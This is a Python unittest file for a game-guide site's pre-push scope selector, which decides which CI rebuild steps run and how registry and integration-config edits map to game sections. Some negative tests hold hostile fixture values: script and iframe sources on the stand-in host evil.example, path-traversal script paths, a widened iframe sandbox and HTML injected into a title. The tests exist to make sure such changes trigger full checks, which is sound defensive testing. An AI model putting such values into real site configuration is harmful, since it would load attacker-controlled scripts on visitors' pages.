"""按改动范围选择重建步骤的自测（scripts/prepush_scope.py）。

运行：python -m unittest tests.test_prepush_scope
"""
import sys
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / 'scripts'))
import prepush_scope as S  # noqa: E402


def step(name, run=''):
    return {'name': name, 'run': run or f'echo {name}'}


def fake_steps():
    return [
        step('Verify guard rejects integration defects', 'python scripts/test_integration_guard.py'),
        step('Rebuild PokeBonk from versioned source',
             'python scripts/derive_pokebonk_evolution.py\npython scripts/build_pokebonk.py'),
        step('Rebuild PokeRogue decision guides', 'python scripts/build_pokerogue.py'),
        step('Rebuild Risk of Rain 2 lightweight tasks',
             'python scripts/build_risk_of_rain_2.py\nnode scripts/test_ror2_compatibility.cjs'),
        step('Rebuild main-site longtail guides', 'python scripts/build_longtail_main.py'),
        step('Rebuild PokeDive lightweight tasks', 'python scripts/build_pokedive.py'),
        step('Build and verify game-scoped discovery', 'python scripts/build_game_discovery.py'),
        step('Verify page-specific game images', 'python scripts/check_guide_images.py'),
        step('Verify clean URLs and matching sitemap and page inventories',
             'python -m unittest tests.test_url_suffix_policy'),
    ]


def names(steps):
    return [s['name'] for s in steps]


class SelectTests(unittest.TestCase):
    def test_empty_or_unknown_runs_full(self):
        kept, _ = S.select_steps([], fake_steps())
        self.assertEqual(len(kept), len(fake_steps()))
        kept, _ = S.select_steps(['*'], fake_steps())
        self.assertEqual(len(kept), len(fake_steps()))

    def test_single_game_keeps_only_that_rebuild(self):
        kept, note = S.select_steps(['risk-of-rain-2/index.html', 'assets/risk-of-rain-2/hub.css'], fake_steps())
        n = names(kept)
        self.assertIn('Rebuild Risk of Rain 2 lightweight tasks', n)
        self.assertNotIn('Rebuild PokeRogue decision guides', n)
        self.assertNotIn('Rebuild PokeBonk from versioned source', n)
        # 校验步骤、主站长尾（写共享目录）、发现页始终保留
        self.assertIn('Verify page-specific game images', n)
        self.assertIn('Rebuild main-site longtail guides', n)
        self.assertIn('Rebuild PokeDive lightweight tasks', n)
        self.assertIn('Build and verify game-scoped discovery', n)
        self.assertIn('跳过 2 个', note)

    def test_data_file_owned_by_game(self):
        kept, _ = S.select_steps(['data/pokebonk-evolution.json'], fake_steps())
        n = names(kept)
        self.assertIn('Rebuild PokeBonk from versioned source', n)
        self.assertNotIn('Rebuild PokeRogue decision guides', n)

    def test_two_games_keep_both(self):
        kept, _ = S.select_steps(['pokerogue/index.html', 'risk-of-rain-2/index.html'], fake_steps())
        n = names(kept)
        self.assertIn('Rebuild PokeRogue decision guides', n)
        self.assertIn('Rebuild Risk of Rain 2 lightweight tasks', n)
        self.assertNotIn('Rebuild PokeBonk from versioned source', n)

    def test_shared_paths_force_full(self):
        for path in ['scripts/prepush_scope.py', 'scripts/register_page.py', 'index.html', 'sitemap.xml',
                     'pages_list.txt', 'guides/builds/x.html', 'config/integrations.json',
                     'data/game-seo.json', 'tests/test_x.py', '.githooks/pre-push']:
            kept, note = S.select_steps(['risk-of-rain-2/index.html', path], fake_steps())
            self.assertEqual(len(kept), len(fake_steps()), path)
            self.assertIn('全量', note, path)

    def test_unknown_new_directory_forces_full(self):
        kept, _ = S.select_steps(['newgame/index.html'], fake_steps())
        self.assertEqual(len(kept), len(fake_steps()))

    def test_unknown_rebuild_step_is_always_kept(self):
        steps = fake_steps() + [step('Rebuild Future Game', 'python scripts/build_future_game.py')]
        kept, _ = S.select_steps(['pokerogue/index.html'], steps)
        self.assertIn('Rebuild Future Game', names(kept))

    def test_check_steps_are_never_dropped(self):
        steps = fake_steps()
        checks = [s['name'] for s in steps if not S.is_rebuild(s)]
        kept, _ = S.select_steps(['risk-of-rain-2/index.html'], steps)
        for c in checks:
            self.assertIn(c, names(kept))


class RealWorkflowTests(unittest.TestCase):
    @staticmethod
    def _parse_workflow_steps(text):
        """Zero-dependency stdlib parser for GitHub Actions workflow steps (name + run)."""
        steps = []
        lines = text.splitlines()
        i = 0
        while i < len(lines):
            line = lines[i]
            m = __import__('re').match(r'^(\s*)-\s+name:\s*(.+?)\s*$', line)
            if not m:
                i += 1
                continue
            indent = len(m.group(1))
            name = m.group(2).strip().strip('"\'')
            run_chunks = []
            i += 1
            while i < len(lines):
                cur = lines[i]
                if cur.strip() and not cur.lstrip().startswith('#'):
                    cur_indent = len(cur) - len(cur.lstrip(' '))
                    if cur_indent <= indent and cur.lstrip().startswith('- '):
                        break
                    if cur_indent < indent:
                        break
                rm = __import__('re').match(r'^\s+run:\s*(.*)$', cur)
                if rm:
                    val = rm.group(1).strip()
                    if val in ('|', '|-', '>', '>-'):
                        run_indent = len(cur) - len(cur.lstrip(' '))
                        i += 1
                        while i < len(lines):
                            bl = lines[i]
                            if bl.strip() and (len(bl) - len(bl.lstrip(' '))) <= run_indent:
                                break
                            run_chunks.append(bl.strip())
                            i += 1
                        continue
                    else:
                        run_chunks.append(val)
                i += 1
            run_text = '\n'.join(run_chunks).strip()
            if run_text and 'ci_summary.py' not in run_text:
                steps.append({'name': name, 'run': run_text})
        return steps

    def test_real_workflow_single_game_keeps_all_checks(self):
        steps = self._parse_workflow_steps(
            (ROOT / '.github/workflows/validate-integrations.yml').read_text(encoding='utf-8')
        )
        self.assertGreater(len(steps), 20)
        kept, note = S.select_steps(['risk-of-rain-2/crossplay/index.html'], steps)
        self.assertLess(len(kept), len(steps))
        checks_all = [s for s in steps if not S.is_rebuild(s)
                      and not any(k in s['name'] for k in S.SYNC_STEPS)]  # 同步测试按专区跳过
        checks_kept = [s for s in kept if not S.is_rebuild(s)]
        self.assertEqual(len(checks_all), len(checks_kept))
        self.assertIn('Rebuild Risk of Rain 2 lightweight tasks', names(kept))

    def test_registered_scripts_exist(self):
        for game, spec in S.GAMES.items():
            for sc in spec['scripts']:
                self.assertTrue((ROOT / 'scripts' / sc).exists(), f'{game}: {sc}')


class RegistryTests(unittest.TestCase):
    """登记文件（pages_list/sitemap/content-dates/game-seo）按条目归属。"""

    def expand(self, path, old, new):
        return S.expand_registry([path], lambda p: old, lambda p: new)

    def test_pages_list_new_game_line_is_scoped(self):
        out = self.expand('pages_list.txt', 'https://megabonk.org/a/\n',
                          'https://megabonk.org/a/\nhttps://megabonk.org/risk-of-rain-2/x/\n')
        self.assertEqual(out, ['risk-of-rain-2/x/'])
        self.assertEqual(S.owner_of(out[0]), 'risk-of-rain-2')

    def test_pages_list_other_area_stays_shared(self):
        out = self.expand('pages_list.txt', 'https://megabonk.org/a/\n',
                          'https://megabonk.org/a/\nhttps://megabonk.org/guides/new/\n')
        self.assertIsNone(S.owner_of(out[0]))

    def test_content_dates_changed_keys_only(self):
        old = '{"https://megabonk.org/pokepath/": "1", "https://megabonk.org/risk-of-rain-2/": "1"}'
        new = '{"https://megabonk.org/pokepath/": "1", "https://megabonk.org/risk-of-rain-2/": "2"}'
        self.assertEqual(self.expand('data/content-dates.json', old, new), ['risk-of-rain-2/'])

    def test_game_seo_pages_only(self):
        old = '{"pages": {"risk-of-rain-2/index.html": {"q": 1}, "brotato/index.html": {"q": 1}}}'
        new = '{"pages": {"risk-of-rain-2/index.html": {"q": 2}, "brotato/index.html": {"q": 1}}}'
        self.assertEqual(self.expand('data/game-seo.json', old, new), ['risk-of-rain-2/index.html'])
        self.assertEqual(self.expand('data/game-seo.json', '{"pages": {}, "x": 0}', '{"pages": {}, "x": 1}'),
                         ['data/game-seo.json'])

    def test_sitemap_added_url_block(self):
        base = '<urlset>\n<url><loc>https://megabonk.org/a/</loc></url>\n'
        new = base + '<url><loc>https://megabonk.org/brotato/z/</loc><lastmod>d</lastmod></url>\n'
        self.assertEqual(self.expand('sitemap.xml', base + '</urlset>', new + '</urlset>'), ['brotato/z/'])
        self.assertEqual(self.expand('sitemap.xml', base + '</urlset>',
                                     new.replace('<urlset>', '<urlset x="1">') + '</urlset>'), ['sitemap.xml'])

    def test_unparseable_or_missing_stays_shared(self):
        self.assertEqual(self.expand('data/content-dates.json', '{', '{}'), ['data/content-dates.json'])
        self.assertEqual(self.expand('pages_list.txt', None, 'x'), ['pages_list.txt'])

    def test_end_to_end_single_game_with_registry(self):
        changed = ['risk-of-rain-2/index.html', 'assets/risk-of-rain-2/hub.css', 'pages_list.txt']
        scoped = S.expand_registry(changed, lambda p: 'https://megabonk.org/a/\n',
                                   lambda p: 'https://megabonk.org/a/\nhttps://megabonk.org/risk-of-rain-2/n/\n')
        kept, note = S.select_steps(scoped, fake_steps())
        self.assertIn('Rebuild Risk of Rain 2 lightweight tasks', names(kept))
        self.assertNotIn('Rebuild PokeBonk from versioned source', names(kept))


class CheckScopeTests(unittest.TestCase):
    def test_touched_games(self):
        self.assertEqual(S.touched_games(['risk-of-rain-2/a/index.html', 'assets/risk-of-rain-2/x.css']), {'risk-of-rain-2'})
        self.assertIsNone(S.touched_games(['risk-of-rain-2/a.html', 'scripts/x.py']))
        self.assertIsNone(S.touched_games([]))
        self.assertIsNone(S.touched_games(['*']))

    def test_env_and_route_filter(self):
        import os
        import check_scope as C
        old = os.environ.pop('PREPUSH_GAMES', None)
        try:
            self.assertIsNone(C.scoped_games())
            self.assertTrue(C.route_in_scope('/anything/x/', None))
            os.environ['PREPUSH_GAMES'] = 'pokepath, brotato'
            g = C.scoped_games()
            self.assertEqual(g, {'pokepath', 'brotato'})
            self.assertTrue(C.route_in_scope('/pokepath/x/', g))
            self.assertTrue(C.route_in_scope('brotato/index.html', g))
            self.assertFalse(C.route_in_scope('/pokerogue/x/', g))
        finally:
            os.environ.pop('PREPUSH_GAMES', None)
            if old is not None:
                os.environ['PREPUSH_GAMES'] = old


class GeneratorOwnershipTests(unittest.TestCase):
    def test_game_generator_scripts_belong_to_game(self):
        self.assertEqual(S.owner_of('scripts/build_risk_of_rain_2.py'), 'risk-of-rain-2')
        self.assertEqual(S.owner_of('scripts/ror2_bulwark.py'), 'risk-of-rain-2')
        self.assertEqual(S.owner_of('scripts/build_pokepath.py'), 'pokepath')

    def test_shared_scripts_stay_shared(self):
        for p in ('scripts/register_page.py', 'scripts/prepush_ci.py', 'scripts/site_analytics.py'):
            self.assertIsNone(S.owner_of(p))


class IntegrationsRegistryTests(unittest.TestCase):
    @staticmethod
    def cfg(include, sha='a', ref='r'):
        import json
        return json.dumps({'version': 1, 'change_reference': ref, 'integrations': [
            {'id': 'adsense-1', 'enabled': True, 'include': include, 'exclude': [],
             'checks': [{'tag': 'script', 'text_sha256': sha, 'count': 1}]}]})

    def expand(self, old, new):
        return S.expand_registry(['config/integrations.json'], lambda p: old, lambda p: new)

    def test_new_page_in_include_list_is_scoped(self):
        out = self.expand(self.cfg(['a/index.html']), self.cfg(['a/index.html', 'risk-of-rain-2/x/index.html']))
        self.assertEqual(out, ['risk-of-rain-2/x/index.html'])
        self.assertEqual(S.owner_of(out[0]), 'risk-of-rain-2')

    def test_other_area_page_stays_full(self):
        out = self.expand(self.cfg(['a/index.html']), self.cfg(['a/index.html', 'guides/new/index.html']))
        self.assertIsNone(S.owner_of(out[0]))

    def test_non_list_changes_stay_shared(self):
        base = self.cfg(['a/index.html'])
        self.assertEqual(self.expand(base, self.cfg(['a/index.html'], sha='b')), ['config/integrations.json'])
        self.assertEqual(self.expand(base, self.cfg(['a/index.html'], ref='other')), ['config/integrations.json'])

    def test_unchanged_lists_give_no_entries(self):
        base = self.cfg(['a/index.html'])
        self.assertEqual(self.expand(base, base), [])

    def test_single_game_include_with_change_reference_and_review_date_stays_scoped(self):
        import json
        old = json.dumps({
            'version': 1, 'review_date': '2026-12-24',
            'change_reference': '2026-12-24 prev batch',
            'protected_containers': {'pokebonk/play/index.html': []},
            'integrations': [
                {'id': 'nitropay-loader', 'kind': 'nitropay', 'enabled': True,
                 'include': ['survivor-ace/index.html'], 'exclude': [],
                 'checks': [{'tag': 'script', 'attrs': {'src': 'https://s.nitropay.com/ads-2373.js'}, 'count': 1}]},
            ],
        })
        new = json.dumps({
            'version': 1, 'review_date': '2026-12-25',
            'change_reference': '2026-12-25 SA-BUQUAN (+2 Survivor: Ace content pages inherit NitroPay once)',
            'protected_containers': {'pokebonk/play/index.html': []},
            'integrations': [
                {'id': 'nitropay-loader', 'kind': 'nitropay', 'enabled': True,
                 'include': [
                     'survivor-ace/index.html',
                     'survivor-ace/ja/drones/index.html',
                     'survivor-ace/tier-list/index.html',
                 ], 'exclude': [],
                 'checks': [{'tag': 'script', 'attrs': {'src': 'https://s.nitropay.com/ads-2373.js'}, 'count': 1}]},
            ],
        })
        out = self.expand(old, new)
        self.assertEqual(S.touched_games(out), {'survivor-ace'})
        steps = fake_steps() + [
            step('Rebuild Survivor Ace task pages', 'python scripts/build_survivor_ace.py'),
            step('Compare integration expectations with previous Git revision', 'python scripts/ci_integrations.py'),
        ]
        kept, note = S.select_steps(out, steps)
        self.assertIn('Rebuild Survivor Ace task pages', names(kept))
        self.assertIn('Compare integration expectations with previous Git revision', names(kept))
        self.assertNotIn('Rebuild PokeBonk from versioned source', names(kept))
        self.assertIn('survivor-ace', note)

    def test_change_reference_blank_invalid_or_with_global_change_forces_full(self):
        import json
        base_obj = {
            'version': 1, 'review_date': '2026-12-24',
            'change_reference': '2026-12-24 prev',
            'baseline_revision': 'abc',
            'protected_containers': {'pokebonk/play/index.html': []},
            'integrations': [
                {'id': 'nitropay-loader', 'kind': 'nitropay', 'enabled': True,
                 'authorization': 'auth-1',
                 'include': ['survivor-ace/index.html'], 'exclude': [],
                 'checks': [{'tag': 'script', 'attrs': {'src': 'https://s.nitropay.com/ads-2373.js'}, 'count': 1}]},
            ],
        }
        old = json.dumps(base_obj)
        for bad_ref in ('', '   ', None, 123):
            mod = json.loads(old)
            mod['change_reference'] = bad_ref
            mod['integrations'][0]['include'].append('survivor-ace/tier-list/index.html')
            self.assertEqual(self.expand(old, json.dumps(mod)), ['config/integrations.json'], repr(bad_ref))
        # 删除 change_reference 必须回退全量
        mod_del = json.loads(old)
        del mod_del['change_reference']
        mod_del['integrations'][0]['include'].append('survivor-ace/tier-list/index.html')
        self.assertEqual(self.expand(old, json.dumps(mod_del)), ['config/integrations.json'])
        # 同时改 protected_containers / baseline_revision / authorization 必须回退全量
        for mutate in (
            lambda d: d['protected_containers'].update({'x.html': []}),
            lambda d: d.update({'baseline_revision': 'def'}),
            lambda d: d['integrations'][0].update({'authorization': 'auth-2'}),
        ):
            mod = json.loads(old)
            mod['change_reference'] = '2026-12-25 SA-BUQUAN'
            mod['integrations'][0]['include'].append('survivor-ace/tier-list/index.html')
            mutate(mod)
            self.assertEqual(self.expand(old, json.dumps(mod)), ['config/integrations.json'])
        # 改动非专区路径 + change_reference 必须回退全量
        mod_main = json.loads(old)
        mod_main['change_reference'] = '2026-12-25 main-site'
        mod_main['integrations'][0]['include'].append('guides/new/index.html')
        self.assertIsNone(S.touched_games(self.expand(old, json.dumps(mod_main))))

    def test_protected_containers_same_game_clone_and_local_script_stays_scoped(self):
        import json
        pv_frame = {
            'tag': 'iframe',
            'attrs': {
                'id': 'game-frame',
                'title': 'PokéVersus original game hosted by pokeversus.com',
                'data-src': 'https://pokeversus.com/',
                'allow': 'autoplay; fullscreen; gamepad',
                'allowfullscreen': None,
                'sandbox': 'allow-scripts allow-same-origin allow-forms allow-pointer-lock allow-orientation-lock',
                'referrerpolicy': 'strict-origin-when-cross-origin',
                'hidden': None,
            },
            'location': 'body',
        }
        old = json.dumps({
            'version': 1,
            'review_date': '2026-12-24',
            'change_reference': '2026-12-24 prev',
            'protected_containers': {'pokeversus/index.html': [pv_frame]},
            'integrations': [
                {'id': 'nitropay-loader', 'kind': 'nitropay', 'enabled': True,
                 'include': ['pokeversus/index.html'], 'exclude': [],
                 'checks': [{'tag': 'script', 'attrs': {'src': 'https://s.nitropay.com/ads-2373.js'}, 'count': 1}]},
            ],
        })
        es_frame = json.loads(json.dumps(pv_frame))
        es_frame['attrs']['title'] = 'PokéVersus juego original alojado en pokeversus.com'
        for local_kind in ('local-script', 'local-functional', 'local-ui'):
            mod = json.loads(old)
            mod['review_date'] = '2026-12-25'
            mod['change_reference'] = '2026-12-25 PV-BUQUAN-1225'
            mod['protected_containers']['pokeversus/es/index.html'] = [es_frame]
            mod['integrations'][0]['include'].append('pokeversus/es/index.html')
            mod['integrations'].append({
                'id': 'pokeversus-tools',
                'kind': local_kind,
                'enabled': True,
                'authorization': '2026-12-25 local read-only filters',
                'include': ['pokeversus/pokemon/index.html'],
                'exclude': [],
                'checks': [{'tag': 'script', 'attrs': {'src': '/assets/pokeversus/tools.js?v=6896cacf'}, 'count': 1}],
            })
            out = self.expand(old, json.dumps(mod))
            self.assertEqual(S.touched_games(out), {'pokeversus'}, local_kind)

    def test_protected_containers_unsafe_mutations_force_full(self):
        import json
        pv_frame = {
            'tag': 'iframe',
            'attrs': {
                'id': 'game-frame',
                'title': 'PokéVersus original game hosted by pokeversus.com',
                'data-src': 'https://pokeversus.com/',
                'sandbox': 'allow-scripts allow-same-origin',
            },
            'location': 'body',
        }
        old = json.dumps({
            'version': 1,
            'protected_containers': {'pokeversus/index.html': [pv_frame]},
            'integrations': [],
        })
        # 1) 引入新第三方域名 data-src -> 必须全量
        mod_new_host = json.loads(old)
        bad_f = json.loads(json.dumps(pv_frame))
        bad_f['attrs']['data-src'] = 'https://evil.example/'
        mod_new_host['protected_containers']['pokeversus/es/index.html'] = [bad_f]
        self.assertEqual(self.expand(old, json.dumps(mod_new_host)), ['config/integrations.json'])

        # 2) 放宽 sandbox -> 必须全量
        mod_sandbox = json.loads(old)
        bad_sb = json.loads(json.dumps(pv_frame))
        bad_sb['attrs']['sandbox'] = 'allow-scripts allow-same-origin allow-top-navigation'
        mod_sandbox['protected_containers']['pokeversus/es/index.html'] = [bad_sb]
        self.assertEqual(self.expand(old, json.dumps(mod_sandbox)), ['config/integrations.json'])

        # 3) 删除既有保护容器 -> 必须全量
        mod_del = json.loads(old)
        del mod_del['protected_containers']['pokeversus/index.html']
        self.assertEqual(self.expand(old, json.dumps(mod_del)), ['config/integrations.json'])

        # 4) 修改既有保护容器 -> 必须全量
        mod_edit = json.loads(old)
        mod_edit['protected_containers']['pokeversus/index.html'][0]['attrs']['title'] = 'Edited'
        self.assertEqual(self.expand(old, json.dumps(mod_edit)), ['config/integrations.json'])

        # 5) 跨专区借用（没有既有容器的专区新增 iframe） -> 必须全量
        mod_cross = json.loads(old)
        mod_cross['protected_containers']['brotato/play/index.html'] = [pv_frame]
        self.assertEqual(self.expand(old, json.dumps(mod_cross)), ['config/integrations.json'])

        # 6) title 夹带 HTML 标签 -> 必须全量
        mod_html = json.loads(old)
        bad_t = json.loads(json.dumps(pv_frame))
        bad_t['attrs']['title'] = '<b>Bad</b>'
        mod_html['protected_containers']['pokeversus/es/index.html'] = [bad_t]
        self.assertEqual(self.expand(old, json.dumps(mod_html)), ['config/integrations.json'])

    def test_review_date_and_new_local_functional_rule_stay_scoped(self):
        import json
        old = json.dumps({
            'version': 1, 'review_date': '2026-12-21',
            'integrations': [
                {'id': 'adsense-1', 'kind': 'adsense', 'enabled': True, 'include': ['poke-survivor/index.html'], 'exclude': [],
                 'checks': [{'tag': 'script', 'attrs': {'src': 'https://example.com/ads.js'}, 'count': 1}]},
            ],
        })
        new = json.dumps({
            'version': 1, 'review_date': '2026-12-23',
            'integrations': [
                {'id': 'adsense-1', 'kind': 'adsense', 'enabled': True,
                 'include': ['poke-survivor/index.html', 'poke-survivor/abilities/index.html'], 'exclude': [],
                 'checks': [{'tag': 'script', 'attrs': {'src': 'https://example.com/ads.js'}, 'count': 1}]},
                {'id': 'poke-survivor-abilities-filter', 'kind': 'functional', 'enabled': True,
                 'include': ['poke-survivor/abilities/index.html'], 'exclude': [],
                 'checks': [{'tag': 'script', 'attrs': {'src': '/assets/poke-survivor/abilities.js'}, 'count': 1}]},
            ],
        })
        out = self.expand(old, new)
        self.assertEqual(S.touched_games(out), {'poke-survivor'})

    def test_new_non_functional_or_external_script_rule_forces_full(self):
        import json
        old = json.dumps({'version': 1, 'review_date': '2026-12-21', 'integrations': []})
        # 非 functional 新规则必须全量
        new_ads = json.dumps({'version': 1, 'review_date': '2026-12-23', 'integrations': [
            {'id': 'adsense-2', 'kind': 'adsense', 'enabled': True, 'include': ['poke-survivor/abilities/index.html'], 'exclude': [],
             'checks': [{'tag': 'script', 'attrs': {'src': '/assets/poke-survivor/abilities.js'}, 'count': 1}]},
        ]})
        self.assertEqual(self.expand(old, new_ads), ['config/integrations.json'])
        # 外域脚本必须全量
        new_ext = json.dumps({'version': 1, 'review_date': '2026-12-23', 'integrations': [
            {'id': 'ps-ext', 'kind': 'functional', 'enabled': True, 'include': ['poke-survivor/abilities/index.html'], 'exclude': [],
             'checks': [{'tag': 'script', 'attrs': {'src': 'https://cdn.example.com/x.js'}, 'count': 1}]},
        ]})
        self.assertEqual(self.expand(old, new_ext), ['config/integrations.json'])
        # 仅改 review_date 无任何条目变动必须全量
        only_date = json.dumps({'version': 1, 'review_date': '2026-12-23', 'integrations': []})
        self.assertEqual(self.expand(old, only_date), ['config/integrations.json'])

    def test_existing_local_script_version_bump_and_auth_stay_scoped(self):
        import copy
        import json

        old_obj = {
            'version': 1,
            'change_reference': '2026-12-23 PokéPath TD (/buquan): initial tools.js',
            'integrations': [
                {'id': 'nitropay-loader', 'kind': 'nitropay', 'enabled': True,
                 'include': ['pokepath/index.html'], 'exclude': [],
                 'checks': [{'tag': 'script', 'attrs': {'src': 'https://s.nitropay.com/ads-2373.js'}, 'count': 1}]},
                {'id': 'pokepath-tools', 'kind': 'functional', 'enabled': True,
                 'authorization': '2026-12-23 local filter tool',
                 'include': ['pokepath/games-like-pokepath/index.html'], 'exclude': [],
                 'checks': [{'tag': 'script', 'attrs': {'src': '/assets/pokepath/tools.js?v=9da0a08e'}, 'count': 1}]},
            ],
        }
        new_obj = {
            'version': 1,
            'change_reference': '2026-12-25 PokéPath TD (/buquan): add items/evolutions/challenges & update tools.js',
            'integrations': [
                {'id': 'nitropay-loader', 'kind': 'nitropay', 'enabled': True,
                 'include': ['pokepath/index.html', 'pokepath/items/index.html'], 'exclude': [],
                 'checks': [{'tag': 'script', 'attrs': {'src': 'https://s.nitropay.com/ads-2373.js'}, 'count': 1}]},
                {'id': 'pokepath-tools', 'kind': 'functional', 'enabled': True,
                 'authorization': '2026-12-25 local filter tool for 6 PokéPath pages',
                 'include': ['pokepath/games-like-pokepath/index.html', 'pokepath/items/index.html'], 'exclude': [],
                 'checks': [{'tag': 'script', 'attrs': {'src': '/assets/pokepath/tools.js?v=dba19f2e'}, 'count': 1}]},
            ],
        }
        dump = lambda obj: json.dumps(obj, ensure_ascii=False)
        old = dump(old_obj)
        new = dump(new_obj)
        out = self.expand(old, new)
        self.assertEqual(S.touched_games(out), {'pokepath'})

        # 仅改 change_reference 无任何条目变动必须回退全量
        only_ref = copy.deepcopy(old_obj)
        only_ref['change_reference'] = '2026-12-25 metadata only'
        self.assertEqual(self.expand(old, dump(only_ref)), ['config/integrations.json'])

        # authorization 置空必须回退全量
        bad_empty_auth = copy.deepcopy(new_obj)
        bad_empty_auth['integrations'][1]['authorization'] = '   '
        self.assertEqual(self.expand(old, dump(bad_empty_auth)), ['config/integrations.json'])

        # 关闭既有本地规则 enabled=False 必须回退全量
        bad_disabled = copy.deepcopy(new_obj)
        bad_disabled['integrations'][1]['enabled'] = False
        self.assertEqual(self.expand(old, dump(bad_disabled)), ['config/integrations.json'])

        # 既有本地规则改为外域脚本或含路径穿越必须回退全量
        bad_ext = copy.deepcopy(new_obj)
        bad_ext['integrations'][1]['checks'][0]['attrs']['src'] = 'https://evil.example/tools.js'
        self.assertEqual(self.expand(old, dump(bad_ext)), ['config/integrations.json'])

        bad_traversal = copy.deepcopy(new_obj)
        bad_traversal['integrations'][1]['checks'][0]['attrs']['src'] = '/assets/pokepath/../shared/tools.js'
        self.assertEqual(self.expand(old, dump(bad_traversal)), ['config/integrations.json'])

        # 修改非本地规则（nitropay-loader）checks 必须回退全量
        bad_ad_chk = copy.deepcopy(new_obj)
        bad_ad_chk['integrations'][0]['checks'][0]['attrs']['src'] = 'https://s.nitropay.com/ads-9999.js'
        self.assertEqual(self.expand(old, dump(bad_ad_chk)), ['config/integrations.json'])

        # 既有本地规则把脚本指向跨专区脚本时必须暴露跨专区而非仅归属单专区
        cross_script = copy.deepcopy(new_obj)
        cross_script['integrations'][1]['checks'][0]['attrs']['src'] = '/assets/brotato/tools.js?v=dba19f2e'
        self.assertEqual(S.touched_games(self.expand(old, dump(cross_script))), {'pokepath', 'brotato'})

    def test_new_and_updated_local_functional_and_local_ui_rules_stay_scoped(self):
        import copy
        import json

        old_obj = {
            'version': 1,
            'review_date': '2026-12-24',
            'change_reference': '2026-12-24 prev',
            'integrations': [
                {'id': 'nitropay-loader', 'kind': 'ad-network', 'enabled': True,
                 'include': ['poke-solaire/index.html'], 'exclude': [],
                 'checks': [{'tag': 'script', 'attrs': {'src': 'https://s.nitropay.com/ads-2373.js'}, 'count': 1}]},
                {'id': 'azeroth-guide-local-tools', 'kind': 'local-ui', 'enabled': True,
                 'authorization': '2026-12-20 azeroth tools',
                 'include': ['azeroth-survivors/index.html'], 'exclude': [],
                 'checks': [{'tag': 'script', 'attrs': {'src': '/assets/azeroth-survivors/tools.js'}, 'count': 1}]},
            ],
        }
        new_add = copy.deepcopy(old_obj)
        new_add['review_date'] = '2026-12-25'
        new_add['change_reference'] = '2026-12-25 PSOL-BUQUAN (+5 pages & local-functional tools.js)'
        new_add['integrations'][0]['include'].extend([
            'poke-solaire/bosses/index.html',
            'poke-solaire/runes/index.html',
        ])
        new_add['integrations'].append({
            'id': 'poke-solaire-tools',
            'kind': 'local-functional',
            'enabled': True,
            'authorization': '2026-12-25 PSOL-BUQUAN local database filter script',
            'include': ['poke-solaire/bosses/index.html', 'poke-solaire/runes/index.html'],
            'exclude': [],
            'checks': [{
                'tag': 'script',
                'attrs': {'src': '/assets/poke-solaire/tools.js'},
                'boolean_attrs': ['defer'],
                'count': 1,
            }],
        })
        dump = lambda obj: json.dumps(obj, ensure_ascii=False)
        old = dump(old_obj)
        out = self.expand(old, dump(new_add))
        self.assertEqual(S.touched_games(out), {'poke-solaire'})
        steps = fake_steps() + [
            step('Rebuild PokeSolaire guides', 'python scripts/build_poke_solaire.py'),
            step('Verify published integrations', 'python scripts/verify_integrations.py'),
            step('Compare integration expectations with previous Git revision', 'python scripts/ci_integrations.py'),
        ]
        kept, note = S.select_steps(out, steps)
        self.assertIn('Rebuild PokeSolaire guides', names(kept))
        self.assertIn('Verify published integrations', names(kept))
        self.assertIn('Compare integration expectations with previous Git revision', names(kept))
        self.assertNotIn('Rebuild PokeBonk from versioned source', names(kept))
        self.assertIn('poke-solaire', note)

        # 修改既有 local-ui 规则（刷新 ?v=、authorization 与 include）仅归属对应专区
        upd_ui = copy.deepcopy(old_obj)
        upd_ui['integrations'][1]['authorization'] = '2026-12-25 azeroth tools refresh'
        upd_ui['integrations'][1]['include'].append('azeroth-survivors/builds/index.html')
        upd_ui['integrations'][1]['checks'][0]['attrs']['src'] = '/assets/azeroth-survivors/tools.js?v=20261225'
        self.assertEqual(S.touched_games(self.expand(old, dump(upd_ui))), {'azeroth-survivors'})

        # 负向：新增 local-functional 但 enabled=False → 回退全量
        bad_disabled = copy.deepcopy(new_add)
        bad_disabled['integrations'][-1]['enabled'] = False
        self.assertEqual(self.expand(old, dump(bad_disabled)), ['config/integrations.json'])

        # 负向：新增 local-functional 含内联 text_sha256 / 外域脚本 / 路径穿越 → 回退全量
        bad_inline = copy.deepcopy(new_add)
        bad_inline['integrations'][-1]['checks'][0]['text_sha256'] = 'deadbeef'
        self.assertEqual(self.expand(old, dump(bad_inline)), ['config/integrations.json'])

        bad_ext = copy.deepcopy(new_add)
        bad_ext['integrations'][-1]['checks'][0]['attrs']['src'] = 'https://cdn.example/tools.js'
        self.assertEqual(self.expand(old, dump(bad_ext)), ['config/integrations.json'])

        bad_trav = copy.deepcopy(new_add)
        bad_trav['integrations'][-1]['checks'][0]['attrs']['src'] = '/assets/poke-solaire/../shared.js'
        self.assertEqual(self.expand(old, dump(bad_trav)), ['config/integrations.json'])

        # 负向：local-functional 引用共享脚本或主站页面 → touched_games 为 None → 回退全量
        bad_shared_js = copy.deepcopy(new_add)
        bad_shared_js['integrations'][-1]['checks'][0]['attrs']['src'] = '/assets/yt-embed.js'
        self.assertIsNone(S.touched_games(self.expand(old, dump(bad_shared_js))))

        bad_main_page = copy.deepcopy(new_add)
        bad_main_page['integrations'][-1]['include'].append('guides/builds/index.html')
        self.assertIsNone(S.touched_games(self.expand(old, dump(bad_main_page))))

        # 负向：local-functional 跨专区引用其他专区脚本 → 同时纳入两个专区
        cross_game = copy.deepcopy(new_add)
        cross_game['integrations'][-1]['checks'][0]['attrs']['src'] = '/assets/brotato/tools.js'
        self.assertEqual(S.touched_games(self.expand(old, dump(cross_game))), {'poke-solaire', 'brotato'})

        # 负向：把既有 local-ui 规则 kind 改为 ad-network → 回退全量
        bad_kind = copy.deepcopy(upd_ui)
        bad_kind['integrations'][1]['kind'] = 'ad-network'
        self.assertEqual(self.expand(old, dump(bad_kind)), ['config/integrations.json'])

    def test_game_seo_single_game_hreflang_group_stays_scoped(self):
        import json
        old = json.dumps({'pages': {'poke-survivor/codes/index.html': {'q': 1}}, 'groups': []})
        new = json.dumps({
            'pages': {'poke-survivor/codes/index.html': {'q': 1}, 'poke-survivor/zh/codes/index.html': {'q': 1}},
            'groups': [{'reason': 'codes', 'pages': {'en': 'poke-survivor/codes/index.html', 'zh-Hans': 'poke-survivor/zh/codes/index.html'}}],
        })
        out = S.expand_registry(['data/game-seo.json'], lambda p: old, lambda p: new)
        self.assertEqual(S.touched_games(out), {'poke-survivor'})
